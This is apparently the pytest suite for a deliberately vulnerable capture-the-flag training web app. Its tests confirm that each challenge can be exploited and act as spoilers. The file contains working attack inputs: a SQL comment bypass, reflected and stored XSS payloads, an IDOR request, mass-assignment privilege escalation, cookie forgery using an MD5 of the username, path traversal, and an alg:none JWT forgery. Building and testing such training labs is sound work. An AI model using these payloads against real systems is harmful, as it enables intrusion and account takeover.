"""Proves every challenge is actually exploitable as documented. These tests ARE the
spoilers for the SQLi, XSS, IDOR, mass-assignment and auth-bypass challenges (they don't
need a live server). See tests/test_live_challenges.py for cmd-injection/SSRF/path
traversal/weak-JWT, which need a running process and are exercised there instead.
"""
from app import create_app
from app.db import FLAGS


def client():
    app = create_app(testing=True)
    return app.test_client()


def test_home_lists_all_ten_challenges():
    c = client()
    r = c.get("/")
    assert r.status_code == 200
    for n in range(1, 11):
        assert f"{n}." in r.get_data(as_text=True)


def test_sqli_normal_login_does_not_leak_flag():
    c = client()
    r = c.post("/challenges/sqli/login", data={"username": "alice", "password": "wrong"})
    assert FLAGS["sqli"] not in r.get_data(as_text=True)


def test_sqli_comment_bypass_captures_flag():
    c = client()
    r = c.post("/challenges/sqli/login", data={"username": "admin' --", "password": "anything"})
    assert FLAGS["sqli"] in r.get_data(as_text=True)


def test_reflected_xss_plain_query_is_safe():
    c = client()
    r = c.get("/challenges/xss/search", query_string={"q": "hiking boots"})
    assert FLAGS["reflected_xss"] not in r.get_data(as_text=True)


def test_reflected_xss_script_tag_captures_flag_and_is_unescaped_in_output():
    c = client()
    r = c.get("/challenges/xss/search", query_string={"q": "<script>alert(1)</script>"})
    body = r.get_data(as_text=True)
    assert FLAGS["reflected_xss"] in body
    assert "<script>alert(1)</script>" in body  # literally unescaped, not &lt;script&gt;


def test_stored_xss_persists_and_captures_flag():
    c = client()
    c.post("/challenges/xss/comments", data={"author": "mallory", "body": "<img src=x onerror=alert(1)>"})
    r = c.get("/challenges/xss/comments")
    body = r.get_data(as_text=True)
    assert FLAGS["stored_xss"] in body
    # must appear as the literal, unescaped tag in the posted comment itself - not
    # Jinja2's default &lt;img ...&gt; escaping (the hint text elsewhere on the page
    # legitimately shows an escaped example, so we check the comment bubble specifically)
    assert '<div class="comment"><strong>mallory</strong>: <img src=x onerror=alert(1)>' in body


def test_idor_own_order_has_no_flag():
    c = client()
    r = c.get("/challenges/idor/orders/1")
    assert FLAGS["idor"] not in r.get_data(as_text=True)


def test_idor_other_users_order_leaks_flag():
    c = client()
    r = c.get("/challenges/idor/orders/3")  # bob's order, viewed as "alice"
    assert FLAGS["idor"] in r.get_data(as_text=True)
    assert "Test widget" in r.get_data(as_text=True)


def test_idor_unknown_order_is_a_normal_404_not_a_crash():
    c = client()
    assert c.get("/challenges/idor/orders/999").status_code == 404


def test_mass_assignment_extra_role_field_escalates_and_captures_flag():
    c = client()
    r = c.post("/challenges/privesc/register", data={"username": "mallory1", "password": "pw", "role": "admin"})
    assert FLAGS["privesc"] in r.get_data(as_text=True)


def test_mass_assignment_without_role_field_stays_user():
    c = client()
    r = c.post("/challenges/privesc/register", data={"username": "normaluser", "password": "pw"})
    assert FLAGS["privesc"] not in r.get_data(as_text=True)


def test_auth_bypass_requires_real_login_normally():
    c = client()
    r = c.get("/challenges/authbypass/account")
    assert FLAGS["auth_bypass"] not in r.get_data(as_text=True)


def test_auth_bypass_forged_remember_cookie_for_admin_captures_flag():
    import hashlib
    c = client()
    c.set_cookie("vulnlab_remember_user", "admin")
    c.set_cookie("vulnlab_remember_token", hashlib.md5(b"admin").hexdigest())
    r = c.get("/challenges/authbypass/account")
    assert FLAGS["auth_bypass"] in r.get_data(as_text=True)


def test_auth_bypass_wrong_token_for_right_username_fails():
    c = client()
    c.set_cookie("vulnlab_remember_user", "admin")
    c.set_cookie("vulnlab_remember_token", "not-the-right-hash")
    r = c.get("/challenges/authbypass/account")
    assert FLAGS["auth_bypass"] not in r.get_data(as_text=True)


def test_cmd_injection_page_loads_without_submitting():
    c = client()
    assert c.get("/challenges/cmdi/ping").status_code == 200


def test_path_traversal_default_report_has_no_flag():
    c = client()
    r = c.get("/challenges/traversal/report", query_string={"name": "q1.txt"})
    assert FLAGS["path_traversal"] not in r.get_data(as_text=True)


def test_path_traversal_escape_captures_flag():
    c = client()
    r = c.get("/challenges/traversal/report", query_string={"name": "../secret_internal.txt"})
    assert FLAGS["path_traversal"] in r.get_data(as_text=True)


def test_weak_jwt_normal_token_is_not_admin():
    c = client()
    c.post("/challenges/jwt/login", data={"username": "guest", "password": "guest"})
    r = c.get("/challenges/jwt/admin")
    assert FLAGS["weak_jwt"] not in r.get_data(as_text=True)


def test_weak_jwt_alg_none_forgery_captures_flag():
    import base64
    import json

    def b64(d: bytes) -> str:
        return base64.urlsafe_b64encode(d).rstrip(b"=").decode()

    header = b64(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = b64(json.dumps({"user": "guest", "role": "admin"}).encode())
    forged = f"{header}.{payload}."

    c = client()
    c.set_cookie("vulnlab_jwt", forged)
    r = c.get("/challenges/jwt/admin")
    assert FLAGS["weak_jwt"] in r.get_data(as_text=True)


def test_weak_jwt_tampered_payload_with_real_alg_is_rejected():
    """Changing the payload but keeping alg=HS256 must fail - only the alg:none path is broken."""
    import base64
    import json

    c = client()
    resp = c.post("/challenges/jwt/login", data={"username": "guest", "password": "guest"})
    raw_cookie = resp.headers.get("Set-Cookie", "")
    token = raw_cookie.split("vulnlab_jwt=")[1].split(";")[0]
    h, p, s = token.split(".")
    payload = json.loads(base64.urlsafe_b64decode(p + "=="))
    payload["role"] = "admin"
    new_p = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b"=").decode()
    tampered = f"{h}.{new_p}.{s}"  # old signature, new payload, same (HS256) alg
    c2 = client()
    c2.set_cookie("vulnlab_jwt", tampered)
    r = c2.get("/challenges/jwt/admin")
    assert FLAGS["weak_jwt"] not in r.get_data(as_text=True)
